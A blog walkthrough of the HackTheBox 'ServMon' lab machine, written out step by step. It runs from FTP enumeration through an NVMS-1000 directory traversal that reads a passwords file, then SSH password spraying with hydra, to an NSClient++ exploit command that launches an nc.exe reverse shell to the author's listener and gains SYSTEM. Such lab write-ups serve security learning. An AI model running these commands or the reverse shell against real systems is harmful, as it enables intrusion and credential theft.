---
title: "Hackthebox ServMon Walkthrough"
description: "Hackthebox ServMon Walkthrough"
date: 2026-11-15 08:46:21 +0530
categories: [Walkthrough]
tags: [hackthebox,ServMon,Walkthrough,Windows]
image :
    path : /assets/img/servmon/banner.png
---

- ServMon is a Windows Easy Level Machine . anonymous FTP hints at a passwords file , an NVMS-1000 directory traversal lets me read it , SSH password spraying lands a user , and an NSClient++ instance bound to localhost gives SYSTEM .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap .

```
$ nmap -sC -sV -p- 10.129.227.77 --min-rate=5000 -oN servmon.nmap

21/tcp    open  ftp           Microsoft ftpd
22/tcp    open  ssh           OpenSSH for_Windows_8.0
80/tcp    open  http          (NVMS-1000)
5666,8443 open  nsclient++
```

- anonymous FTP is allowed . under `Users` there are notes from Nathan and Nadine : Nathan's mentions a `Passwords.txt` on his desktop , and Nadine's warns about NVMS and NSClient .

```
ftp> get Users/Nathan/Notes to do.txt
ftp> get Users/Nadine/Confidential.txt
```

![](/assets/img/servmon/20251105220440.png)
![](/assets/img/servmon/20251105220815.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the web app on 80 is NVMS-1000 , which has a well-known directory traversal ( `CVE-2019-20085` ) . i use it to read the passwords file Nathan left on his desktop .

![](/assets/img/servmon/20251105221435.png)

```
$ curl "http://10.129.227.77/../../../../../../../../../../users/Nathan/Desktop/Passwords.txt" --path-as-is
1nsp3ctTh3Way2Mars!
Th3r34r3To0M4nyTrait0r5!
L1k3B1gBut7s@W0rk
...
```

- i spray that list against SSH for both users with hydra , and nadine hits .

```
$ hydra -L user.txt -P pass.txt ssh://10.129.227.77
[22][ssh] login: nadine   password: L1k3B1gBut7s@W0rk
nadine@SERVMON> type user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- NSClient++ is installed and its web UI listens on `8443` , but only on localhost . its config stores the admin password , which i can read from the box as nadine .

```
nadine@SERVMON> nscp web -- password --display
Current password: ew2x6SsGTxjRwXOT
```

![](/assets/img/servmon/20251105230252.png)

- NSClient++ runs as SYSTEM and lets an authenticated admin register "external scripts" that it then executes . i tunnel to the local 8443 , upload nc , and use the known privesc exploit with that password to register a script that calls my listener .

![](/assets/img/servmon/20251105232445.png)

```
$ python3 exploit.py "C:\Temp\nc.exe 10.10.14.186 1234 -e cmd.exe" https://127.0.0.1:8443 ew2x6SsGTxjRwXOT
```

```
$ nc -nvlp 1234
C:\Program Files\NSClient++> whoami
nt authority\system
C:\Users\Administrator\Desktop> type root.txt
```

- ServMon done . FTP breadcrumbs , an NVMS traversal to read the password list , SSH spraying for the user , and the NSClient++ external-scripts feature for SYSTEM .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
